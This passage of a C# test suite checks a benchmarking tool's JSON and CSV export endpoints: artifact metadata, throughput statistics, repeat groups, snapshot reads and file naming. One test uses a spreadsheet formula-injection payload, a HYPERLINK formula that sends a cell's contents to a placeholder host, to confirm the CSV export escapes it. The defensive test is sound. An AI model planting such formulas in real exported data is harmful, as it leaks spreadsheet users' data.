            "reviewState, tenth from the end, per row: " + string.Join("|", states));
    }

    [Test]
    public async Task ExportJson_SchemaFiveCarriesTheReviewArtifactMetadataAndToolTiming_NeverArtifactContent()
    {
        await using var context = CreateContext();
        ArrangeProject(context);
        var artifactId = Guid.Parse("b0000000-0000-0000-0000-000000000001");
        ArrangeRuns(context, Run(BenchmarkPrimaryStatus.Succeeded, judgeAttemptId: Guid.Parse("b0000000-0000-0000-0000-000000000002")) with
        {
            ToolCallCount = 2,
            ToolTimeMs = 640,
            Review = new BenchmarkRunReviewRecord
            {
                Id = Guid.NewGuid(),
                RunId = RunId,
                State = BenchmarkReviewStates.Approved,
                Score = 70,
                Criteria = [],
                PolicyRevisionId = null,
                Notes = "fine",
                Version = 1,
                CreatedAtUtc = 30,
                UpdatedAtUtc = 40
            },
            Artifacts =
            [
                new BenchmarkRunArtifactRecord
                {
                    Id = artifactId,
                    RunId = RunId,
                    JudgeAttemptId = Guid.Parse("b0000000-0000-0000-0000-000000000002"),
                    CriterionId = "tests",
                    Kind = BenchmarkRunArtifactKinds.PythonTestsStdout,
                    MediaType = "text/plain; charset=utf-8",
                    ByteCount = 12,
                    ContentHash = "abc123",
                    CreatedAtUtc = 35
                }
            ]
        });
        using var client = context.Factory.CreateClient();
        using var request = Authorized(context.Factory, Api + $"/projects/{ProjectId}/export");

        using var response = await client.SendAsync(request);
        using var document = JsonDocument.Parse(await response.Content.ReadAsStringAsync());

        AssertEx.Equal(HttpStatusCode.OK, response.StatusCode);
        var run = document.RootElement.GetProperty("runs")[0];
        AssertEx.Equal(expected: 2, run.GetProperty("toolCallCount").GetInt32());
        AssertEx.Equal(expected: 640, run.GetProperty("toolTimeMs").GetInt64());
        AssertEx.Equal("approved", run.GetProperty("review").GetProperty("state").GetString());
        AssertEx.True(run.GetProperty("review").GetProperty("policyCurrent").GetBoolean(), "No policy then and now: the review is current.");
        var artifact = run.GetProperty("artifacts")[0];
        AssertEx.True(artifact.EnumerateObject()
                              .Select(static property => property.Name)
                              .SequenceEqual(["id", "kind", "criterionId", "judgeAttemptId", "byteCount", "contentHash"], StringComparer.Ordinal),
            "Artifact metadata only: no content or media type rides the export.");
        AssertEx.Equal(artifactId.ToString("D"), artifact.GetProperty("id").GetString());
    }

    [Test]
    public async Task ExportCsv_ForAValueASpreadsheetWouldEvaluate_EscapesItAsText()
    {
        // `model`, `modelGroupKey` and `quant` come from an operator-installed model name (or an HF repo id), and
        // `stopReason` is provider text stored verbatim. Opened in Excel or LibreOffice with formula evaluation on, a
        // leading `=`/`+`/`-`/`@`/tab/CR turns a data cell into a formula. Zero-cost to close, so it is closed.
        await using var context = CreateContext();
        ArrangeProject(context);
        ArrangeRuns(context,
            Run(BenchmarkPrimaryStatus.Succeeded, modelName: "=HYPERLINK(\"http://x/\"&A1,\"ok\")") with
            {
                PrimaryStopReason = "@stop"
            });
        using var client = context.Factory.CreateClient();
        using var request = Authorized(context.Factory, Api + $"/projects/{ProjectId}/export.csv");

        using var response = await client.SendAsync(request);
        var body = await response.Content.ReadAsStringAsync();

        AssertEx.Equal(HttpStatusCode.OK, response.StatusCode);
        var row = body.Split("\r\n", StringSplitOptions.RemoveEmptyEntries)[1];

        // Quoted with a leading apostrophe — the spreadsheet-standard text escape, which readers strip back off — with
        // the embedded quotes still doubled per RFC 4180.
        AssertEx.Contains(row, "\"'=HYPERLINK(\"\"http://x/\"\"&A1,\"\"ok\"\")\"");
        AssertEx.Contains(row, ",\"'@stop\",");
    }

    [Test]
    [Arguments("=formula")]
    [Arguments("+formula")]
    [Arguments("-formula")]
    [Arguments("@formula")]
    [Arguments("\tformula")]
    [Arguments("\rformula")]
    public void ExportCsv_FieldBeginningWithAFormulaSignificantCharacter_IsQuotedAsText(string value)
    {
        AssertEx.Equal($"\"'{value}\"", BenchmarkExportCsv.Field(value));
    }

    [Test]
    public async Task ExportCsv_IsOfferedAsAnAttachmentNamedAfterTheProjectAndTheMinute()
    {
        await using var context = CreateContext();
        ArrangeProject(context);
        ArrangeRuns(context, Run());
        using var client = context.Factory.CreateClient();
        using var request = Authorized(context.Factory, Api + $"/projects/{ProjectId}/export.csv");

        using var response = await client.SendAsync(request);

        AssertEx.Equal(HttpStatusCode.OK, response.StatusCode);
        var disposition = response.Content.Headers.ContentDisposition;
        AssertEx.NotNull(disposition);
        AssertEx.Equal("attachment", disposition!.DispositionType);
        var fileName = disposition.FileNameStar ?? disposition.FileName?.Trim('"');
        AssertEx.NotNull(fileName);
        AssertEx.True(fileName!.StartsWith("benchmark-project-", StringComparison.Ordinal));
        AssertEx.True(fileName.EndsWith(".csv", StringComparison.Ordinal));
        var stamp = fileName["benchmark-project-".Length..^".csv".Length];
        AssertEx.True(DateTime.TryParseExact(stamp, "yyyyMMdd-HHmm", CultureInfo.InvariantCulture, DateTimeStyles.None, out _));
    }

    [Test]
    public async Task ExportCsv_UsesTheListingProjectionWithoutReadingFullRunsOrSnapshots()
    {
        await using var context = CreateContext();
        ArrangeProject(context);
        ArrangeRuns(context, Run());
        using var client = context.Factory.CreateClient();
        using var request = Authorized(context.Factory, Api + $"/projects/{ProjectId}/export.csv");

        using var response = await client.SendAsync(request);

        AssertEx.Equal(HttpStatusCode.OK, response.StatusCode);
        AssertEx.Equal(expected: 0, context.Snapshots.Deserialized,
            "CSV contains only listing columns and must not deserialize a frozen runtime snapshot.");
        _ = context.Stores.Runs.DidNotReceive().GetRunPayloadAsync(Arg.Any<Guid>(), Arg.Any<CancellationToken>());
        _ = context.Stores.Runs.DidNotReceive().GetRunAsync(Arg.Any<Guid>(), Arg.Any<CancellationToken>());
    }

    [Test]
    public async Task ExportJson_PreservesStoreOrderAndWithholdsStaleKldNumbersAsNull()
    {
        await using var context = CreateContext();
        var secondRunId = Guid.Parse("60000000-0000-0000-0000-000000000006");
        context.Stores.Projects.GetProjectAsync(ProjectId, Arg.Any<CancellationToken>())
               .Returns(Project() with
               {
                   FidelityEnabled = true,
                   FidelityKldEnabled = true,
                   FidelityKldBaseModelName = "base.gguf",
                   FidelityKldBaseFingerprint = BaseFingerprint
               });
        ArrangeEmptySuite(context);
        var currentDigest = BenchmarkKldCacheKey.Create(BaseFingerprint, BenchmarkFidelityCorpus.Require().Sha256,
            BenchmarkFidelityPolicy.DefaultChunks).Digest;
        ArrangeRuns(context,
            Run(BenchmarkPrimaryStatus.Succeeded, runId: secondRunId) with
            {
                Fidelity = Fidelity("v1:" + new string('9', 64))
            },
            Run(BenchmarkPrimaryStatus.Succeeded) with
            {
                Fidelity = Fidelity(currentDigest)
            });
        using var client = context.Factory.CreateClient();
        using var request = Authorized(context.Factory, Api + $"/projects/{ProjectId}/export");

        using var response = await client.SendAsync(request);
        using var document = JsonDocument.Parse(await response.Content.ReadAsStringAsync());

        AssertEx.Equal(HttpStatusCode.OK, response.StatusCode);
        var runs = document.RootElement.GetProperty("runs");
        AssertEx.Equal(secondRunId.ToString(), runs[0].GetProperty("id").GetString());
        AssertEx.Equal(RunId.ToString(), runs[1].GetProperty("id").GetString());
        var stale = runs[0].GetProperty("fidelity");
        AssertEx.Equal(BenchmarkFidelityKldStates.Stale, stale.GetProperty("kldState").GetString());
        AssertEx.Equal(JsonValueKind.Null, stale.GetProperty("kldMean").ValueKind);
        AssertEx.Equal(JsonValueKind.Null, stale.GetProperty("kldP99").ValueKind);
        AssertEx.Equal(JsonValueKind.Null, stale.GetProperty("topTokenAgreement").ValueKind);
        AssertEx.Equal(6.7977d, stale.GetProperty("perplexityMean").GetDouble());
        AssertEx.Equal(BenchmarkFidelityKldStates.Ok, runs[1].GetProperty("fidelity").GetProperty("kldState").GetString());
    }

    [Test]
    public async Task ExportJson_WithAJudgePolicyStoredUnderAnOlderPromptVersion_StillExports()
    {
        // Same decode as the project detail (BenchmarkRecordService.GetProjectDetailAsync). A version constant moving must not
        // take the export down with it — the export is how an operator rescues a project's numbers.
        await using var context = CreateContext();
        ArrangeProject(context);
        ArrangeRuns(context, Run());
        var policy = new BenchmarkJudgePolicyV1(new BenchmarkJudgePolicyModelV1("judge.gguf", "v1:" + new string('a', 64), ["aaa"]),
            4096,
            BenchmarkJudgePolicyVersions.PromptVersion - 1,
            BenchmarkJudgePolicyVersions.OutputSchemaVersion,
            BenchmarkJudgePolicySamplingV1.FromSnapshot(BenchmarkFrozenPolicies.DeterministicSampling()),
            BenchmarkJudgeRubricDefaults.Default(),
            ReferenceAnswer: null);
        context.Stores.Judging.GetCurrentJudgePolicyRevisionAsync(ProjectId, Arg.Any<CancellationToken>())
               .Returns(new BenchmarkJudgePolicyRevisionRecord
               {
                   Id = Guid.NewGuid(),
                   ProjectId = ProjectId,
                   Revision = 2,
                   PolicyJson = BenchmarkJudgeSerialization.SerializePolicy(policy),
                   PolicyHash = new string('h', 64),
                   ReferenceExecutionKey = "cohort-key",
                   CohortGeneration = 3,
                   CreatedAtUtc = 10
               });
        using var client = context.Factory.CreateClient();
        using var request = Authorized(context.Factory, Api + $"/projects/{ProjectId}/export");

        using var response = await client.SendAsync(request);
        var body = await response.Content.ReadAsStringAsync();

        AssertEx.Equal(HttpStatusCode.OK, response.StatusCode);
        using var document = JsonDocument.Parse(body);
        var judge = document.RootElement.GetProperty("project").GetProperty("judge");
        AssertEx.Equal(BenchmarkJudgePolicyVersions.PromptVersion - 1, judge.GetProperty("promptVersion").GetInt32());
        AssertEx.True(judge.GetProperty("promptVersionOutdated").GetBoolean());
    }

    private static void ArrangeProject(Context context)
    {
        context.Stores.Projects.GetProjectAsync(ProjectId, Arg.Any<CancellationToken>()).Returns(Project());
        ArrangeEmptySuite(context);
    }

    private static void ArrangeEmptySuite(Context context)
    {
        // The suite sections of schema 4. A project with no item rows is the pre-suite shape these tests describe, so
        // both come back empty rather than absent — the export still has to say what the ranking counted.
        context.Stores.TaskItems.ListTaskItemsAsync(ProjectId, Arg.Any<CancellationToken>()).Returns([]);
        context.Stores.Runs.ListCellsAsync(ProjectId, Arg.Any<CancellationToken>())
               .Returns(new BenchmarkCellPage
               {
                   Cells = [],
                   RankCohort = new BenchmarkRankCohort
                   {
                       PolicyRevision = 2,
                       ExecutionKey = "cohort-key",
                       CohortGeneration = 3,
                       RankedCount = 1,
                       TotalScored = 1
                   },
                   ScorableItemCount = 0
               });
    }

    private static void ArrangeRuns(Context context, params BenchmarkRunRecord[] runs)
    {
        context.Stores.Runs.ListAllRunsAsync(ProjectId, Arg.Any<CancellationToken>())
               .Returns(new BenchmarkRunPage
               {
                   Items = runs.Select(static run => run with
                   {
                       Rank = 1
                   }).ToArray(),
                   TotalCount = runs.Length,
                   RankCohort = new BenchmarkRankCohort
                   {
                       PolicyRevision = 2,
                       ExecutionKey = "cohort-key",
                       CohortGeneration = 3,
                       RankedCount = 1,
                       TotalScored = 1
                   }
               });
        foreach (var run in runs)
        {
            context.Stores.Runs.GetRunPayloadAsync(run.Id, Arg.Any<CancellationToken>()).Returns(run);
        }
    }

    private static void ArrangeVerdict(Context context, Guid attemptId)
    {
        var stored = BenchmarkJudgeSerialization.SerializeResult(new BenchmarkJudgeResultV2(BenchmarkJudgePolicyVersions.OutputSchemaVersion,
            [new BenchmarkJudgeCriterionScoreV2("correctness", 8, "clear and correct")],
            "solid answer",
            80,
            "v1:aggregate"));
        context.Stores.Judging.GetJudgeAttemptAsync(attemptId, Arg.Any<CancellationToken>())
               .Returns(new BenchmarkJudgeAttemptRecord
               {
                   Id = attemptId,
                   RunId = RunId,
                   Sequence = 1,
                   PolicyRevisionId = Guid.NewGuid(),
                   CohortGeneration = 1,
                   JudgeRuntimeJson = null,
                   JudgeExecutionKey = null,
                   Status = BenchmarkJudgeAttemptStatus.Succeeded,
                   ResultJson = stored,
                   Score = 80,
                   ErrorMessage = null,
                   EnqueuedAtUtc = 0,
                   StartedAtUtc = null,
                   CompletedAtUtc = null,
                   Version = 1
               });
    }

    private static BenchmarkProjectRecord Project() =>
        new()
        {
            Id = ProjectId,
            Name = "Project",
            CoreTaskJson = Encoding.UTF8.GetBytes("\"Answer exactly.\""),
            ContextTokens = 4096,
            AgentDefinitionId = AgentId,
            JudgeEnabled = false,
            CurrentJudgePolicyRevisionId = null,
            IsFrozen = true,
            Version = 4,
            CreatedAtUtc = 10,
            UpdatedAtUtc = 20
        };

    [Test]
    public async Task ExportJson_SummarizesEachRepeatGroupAndTranslatesItIntoLlamaBenchFields()
    {
        await using var context = CreateContext();
        ArrangeProject(context);
        var groupId = Guid.Parse("60000000-0000-0000-0000-000000000006");

        // Two measured repeats plus the warm-up they exist to control for. pp is 100 tokens over 500 ms (200/s) and
        // 200 over 2000 ms (100/s); tg is 50 over 1000 ms (50/s) and 70 over 700 ms (100/s). The two repeats carry
        // DIFFERENT token counts on purpose — an answer-variance group answers at different lengths, which is the
        // whole thing it measures, so the llama-bench row's nPrompt/nGen must be the group mean rather than the
        // first run's reading.
        ArrangeRuns(context,
            Grouped(groupId, repeatIndex: 0, warmup: true, ttftMs: 999, promptTokens: 9999, promptMs: 10, generationTokens: 9999, generationMs: 10),
            Grouped(groupId, repeatIndex: 1, warmup: false, ttftMs: 100, promptTokens: 100, promptMs: 500, generationTokens: 50, generationMs: 1000),
            Grouped(groupId, repeatIndex: 2, warmup: false, ttftMs: 200, promptTokens: 200, promptMs: 2000, generationTokens: 70, generationMs: 700));
        using var client = context.Factory.CreateClient();
        using var request = Authorized(context.Factory, Api + $"/projects/{ProjectId}/export");

        using var response = await client.SendAsync(request);
        var body = await response.Content.ReadAsStringAsync();

        AssertEx.Equal(HttpStatusCode.OK, response.StatusCode);
        using var document = JsonDocument.Parse(body);
        var groups = document.RootElement.GetProperty("repeatGroups");
        AssertEx.Equal(expected: 1, groups.GetArrayLength(), "The three runs are one group, not three.");
        var group = groups[0];
        AssertEx.Equal(groupId.ToString(), group.GetProperty("repeatGroupId").GetString());
        AssertEx.Equal(expected: 2, group.GetProperty("runIds").GetArrayLength(), "The warm-up is excluded — absorbing the first launch is its job.");

        var ttft = group.GetProperty("ttftMs");
        AssertEx.Equal(expected: 2, ttft.GetProperty("sampleCount").GetInt32());
        AssertEx.Equal(expected: 150d, ttft.GetProperty("mean").GetDouble());
        AssertEx.Equal(Math.Sqrt(5000), ttft.GetProperty("stdDev").GetDouble(), "Sample (n-1) standard deviation: the repeats are samples of a process.");
        AssertEx.Equal(expected: 2, ttft.GetProperty("samples").GetArrayLength(), "The raw readings ride along, so a reader can summarize differently.");

        AssertEx.Equal(expected: 150d, group.GetProperty("promptTokensPerSecond").GetProperty("mean").GetDouble());
        AssertEx.Equal(expected: 75d, group.GetProperty("generationTokensPerSecond").GetProperty("mean").GetDouble());

        // The warm-up's wild counts are excluded here too, not just from the rates.
        AssertEx.Equal(expected: 150d, group.GetProperty("meanPromptTokens").GetDouble());
        AssertEx.Equal(expected: 60d, group.GetProperty("meanGenerationTokens").GetDouble());

        // llama-bench's own shape: a prompt-processing row and a token-generation row, in its field names.
        var rows = document.RootElement.GetProperty("llamaBench");
        AssertEx.Equal(expected: 2, rows.GetArrayLength());
        AssertEx.Equal(expected: 150, rows[0].GetProperty("nPrompt").GetInt32(), "The group MEAN of 100 and 200, not the first run's 100.");
        AssertEx.Equal(expected: 0, rows[0].GetProperty("nGen").GetInt32());
        AssertEx.Equal(expected: 150d, rows[0].GetProperty("avgTs").GetDouble());
        AssertEx.Equal(Math.Sqrt(5000), rows[0].GetProperty("stddevTs").GetDouble());
        AssertEx.Equal(expected: 0, rows[1].GetProperty("nPrompt").GetInt32());
        AssertEx.Equal(expected: 60, rows[1].GetProperty("nGen").GetInt32(), "The group MEAN of 50 and 70, not the first run's 50.");
        AssertEx.Equal(expected: 75d, rows[1].GetProperty("avgTs").GetDouble());
        AssertEx.Equal(expected: 2, rows[1].GetProperty("samples").GetInt32());
    }

    /// <summary>Below two readings n-1 has no spread to report: 0, as the SPA and llama-bench report it; no reading at all stays null.</summary>
    [Test]
    public void Summarize_WithFewerThanTwoReadings_ReportsZeroSpreadAndNullWhenEmpty()
    {
        var single = BenchmarkExportStatistics.Summarize([42d, null]);
        var empty = BenchmarkExportStatistics.Summarize([null]);

        AssertEx.Equal(expected: 1, single.SampleCount);
        AssertEx.Equal(expected: 42d, single.Mean);
        AssertEx.Equal(expected: 0d, single.StdDev);
        AssertEx.Equal(expected: 0, empty.SampleCount);
        AssertEx.Null(empty.StdDev);
    }

    [Test]
    public async Task ExportJson_ReadsTheFrozenSnapshotOncePerGroupRatherThanOncePerRun()
    {
        // Deserializing a snapshot RE-HASHES it to validate, and a llama-bench row only ever reads the first run of
        // its group. Paying that per run made a fifty-run project do fifty verifications to use five answers.
        await using var context = CreateContext();
        ArrangeProject(context);
        var groupId = Guid.Parse("70000000-0000-0000-0000-000000000007");
        ArrangeRuns(context,
            Grouped(groupId, repeatIndex: 0, warmup: false, ttftMs: 100, promptTokens: 100, promptMs: 500, generationTokens: 50, generationMs: 1000),
            Grouped(groupId, repeatIndex: 1, warmup: false, ttftMs: 200, promptTokens: 100, promptMs: 500, generationTokens: 50, generationMs: 1000),
            Grouped(groupId, repeatIndex: 2, warmup: false, ttftMs: 300, promptTokens: 100, promptMs: 500, generationTokens: 50, generationMs: 1000),
            Grouped(Guid.Parse("80000000-0000-0000-0000-000000000008"), repeatIndex: 0, warmup: false, ttftMs: 400, promptTokens: 100, promptMs: 500,
                generationTokens: 50, generationMs: 1000));
        using var client = context.Factory.CreateClient();
        using var request = Authorized(context.Factory, Api + $"/projects/{ProjectId}/export");

        using var response = await client.SendAsync(request);
        var body = await response.Content.ReadAsStringAsync();

        AssertEx.Equal(HttpStatusCode.OK, response.StatusCode);
        AssertEx.Equal("application/json; charset=utf-8", response.Content.Headers.ContentType?.ToString());
        AssertEx.Equal(expected: 2, context.Snapshots.Deserialized, "Four runs, two groups: one snapshot read per group.");
        using var document = JsonDocument.Parse(body);
        AssertEx.Equal(expected: 4, document.RootElement.GetProperty("runs").GetArrayLength(),
            "Unreadable snapshot facts must not discard otherwise exportable runs.");
        AssertEx.Equal(expected: 2, document.RootElement.GetProperty("repeatGroups").GetArrayLength(),
            "Snapshot recovery must retain both repeat groups.");
    }

    [Test]
    public async Task ExportJson_ForARunFrozenWithABudgetTheModelCannotHonour_SaysSoOnTheRun()
    {
        // The budget is exported and shown either way, so the run detail is the only place that can say it was never
        // applied. The budget is the flat column; its applicability is read straight off the frozen snapshot.
        await using var context = CreateContext();
        ArrangeProject(context);
        ArrangeRuns(context,
            Run() with
            {
                RuntimeSnapshotJson = Encoding.UTF8.GetBytes("{\"primarySampling\":{\"reasoningBudgetTokens\":4096,\"reasoningBudgetEnforceable\":false}}"),
                ReasoningBudgetTokens = 4096
            });
        using var client = context.Factory.CreateClient();
        using var request = Authorized(context.Factory, Api + $"/projects/{ProjectId}/export");

        using var response = await client.SendAsync(request);
        var body = await response.Content.ReadAsStringAsync();

        AssertEx.Equal(HttpStatusCode.OK, response.StatusCode);
        using var document = JsonDocument.Parse(body);
        var run = document.RootElement.GetProperty("runs")[0];
        AssertEx.Equal(expected: 4096, run.GetProperty("reasoningBudgetTokens").GetInt32());
        AssertEx.False(run.GetProperty("reasoningBudgetApplicable").GetBoolean(),
            "A pinned budget the frozen model cannot honour must be reported as inapplicable, not silently dropped.");

        // The snapshot itself stays unexposed — two scalars are lifted out of it, never the payload.
        AssertEx.False(body.Contains("primarySampling", StringComparison.Ordinal));
    }

    [Test]
    public async Task ExportJson_ForRunsThatMeasuredNothing_ReportsNoGroupsRatherThanZeroes()
    {
        // A run that reported no timings must contribute no sample. Summarizing it as zero would put an invented
        // measurement into the mean of every group it lands in.
        await using var context = CreateContext();
        ArrangeProject(context);
        ArrangeRuns(context, Run());
        using var client = context.Factory.CreateClient();
        using var request = Authorized(context.Factory, Api + $"/projects/{ProjectId}/export");

        using var response = await client.SendAsync(request);
        var body = await response.Content.ReadAsStringAsync();

        using var document = JsonDocument.Parse(body);
        AssertEx.Equal(expected: 0, document.RootElement.GetProperty("repeatGroups").GetArrayLength());
        AssertEx.Equal(expected: 0, document.RootElement.GetProperty("llamaBench").GetArrayLength());
    }

    private static BenchmarkRunRecord Grouped(Guid groupId,
        int repeatIndex,
        bool warmup,
        double ttftMs,
        int promptTokens,
        double promptMs,
        int generationTokens,
        double generationMs) =>
        Run(BenchmarkPrimaryStatus.Succeeded, runId: Guid.NewGuid()) with
        {
            RepeatGroupId = groupId,
            RepeatIndex = repeatIndex,
            IsWarmup = warmup,
            Throughput = new BenchmarkRunThroughput
            {
                TtftMs = ttftMs,
                PromptTokens = promptTokens,
                PromptMs = promptMs,
                GenerationTokens = generationTokens,
                GenerationMs = generationMs,
                CachedPromptTokens = 0,
                SegmentCount = 1
            }
        };

    private static BenchmarkRunRecord Run(BenchmarkPrimaryStatus primary = BenchmarkPrimaryStatus.Queued,
        string? output = null,
        Guid? judgeAttemptId = null,
        string modelName = "model",
        Guid? runId = null) =>
        new()
        {
            Id = runId ?? RunId,
            ProjectId = ProjectId,
            RuntimeSnapshotJson = Encoding.UTF8.GetBytes("secret-runtime"),
            PrimaryModelName = modelName,
            PrimaryModelOrigin = LocalModelOrigin.Imported,
            ModelContentFingerprint = "v1:aggregate",
            AgentName = "Agent",
            AgentDefinitionId = Guid.Empty,
            AgentVersion = 2,
            RequestedContextTokens = 4096,
            PrimaryStatus = primary,
            EffectiveContextTokens = null,
            DurationMs = null,
            TotalTokens = null,
            TokensPerSecond = null,
            OutputPartsJson = output is null ? null : Encoding.UTF8.GetBytes(output),
            LastStreamSequence = 0,
            UserScore = null,
            PrimaryErrorMessage = null,
            Version = 3,
            CreatedAtUtc = 10,
            StartedAtUtc = null,
            PrimaryCompletedAtUtc = null,
            UpdatedAtUtc = 20,
            Judge = new BenchmarkRunJudgeView
            {
                State = judgeAttemptId is null ? BenchmarkRunJudgeStates.None : BenchmarkRunJudgeStates.Succeeded,
                AttemptId = judgeAttemptId,
                Score = null,
                PolicyRevision = null,
                PolicyRevisionId = null,
                AttemptSequence = null,
                CohortGeneration = null,
                ExecutionKey = null,
                ErrorMessage = null,
                PolicyCurrent = false,
                ExecutionCurrent = false,
                RankExclusionReason = null
            }
        };

    private static BenchmarkRunRecord WithReason(BenchmarkRunRecord run, string reason) =>
        run with
        {
            Judge = run.Judge! with
            {
                RankExclusionReason = reason
            }
        };

    private static HttpRequestMessage Authorized(TestServerWebAppFactory factory, string path)
    {
        var request = new HttpRequestMessage(HttpMethod.Get, path);
        factory.AddNodeBearerToken(request);
        request.Headers.Add("Origin", "http://localhost");
        return request;
    }

    private static Context CreateContext() =>
        new();

    private sealed class Context : IAsyncDisposable
    {
        public BenchmarkStoreSubstitutes Stores { get; } = new();

        /// <summary>Counts snapshot reads, which is the only way to see that the export stopped paying for one per run.</summary>
        public CountingSnapshotFactory Snapshots { get; } = new();

        public RecordingLogger<BenchmarkExportQuery> Logger { get; } = new();

        public TestServerWebAppFactory Factory { get; }

        public Context() =>
            Factory = new TestServerWebAppFactory
            {
                ConfigureAdditionalTestServices = services =>
                {
                    Stores.ReplaceIn(services);
                    services.RemoveAll<IBenchmarkRuntimeSnapshotFactory>();
                    services.AddSingleton<IBenchmarkRuntimeSnapshotFactory>(Snapshots);
                    services.AddSingleton<ILogger<BenchmarkExportQuery>>(Logger);
                }
            };

        public ValueTask DisposeAsync() =>
            Factory.DisposeAsync();
    }

    /// <summary>
    ///     Counts <see cref="IBenchmarkRuntimeSnapshotFactory.Deserialize" /> and then refuses, which is what these
    ///     runs' placeholder payloads do against the real factory anyway — the export logs it and leaves the row's
    ///     model facts empty. Hand-written rather than substituted: the method takes a <c>ReadOnlySpan</c>, which a
    ///     mocking proxy cannot record.
    /// </summary>
    private sealed class CountingSnapshotFactory : IBenchmarkRuntimeSnapshotFactory
    {
        public int Deserialized { get; private set; }

        public BenchmarkRuntimeSnapshotV1 Create(BenchmarkRuntimeSnapshotInput input) =>
            throw new NotSupportedException();

        public byte[] Serialize(BenchmarkRuntimeSnapshotV1 snapshot) =>
            throw new NotSupportedException();

        public BenchmarkRuntimeSnapshotV1 Deserialize(ReadOnlySpan<byte> payload)
        {
            Deserialized++;
            throw new BenchmarkSnapshotException("The export test does not model a readable snapshot.");
        }
    }
}
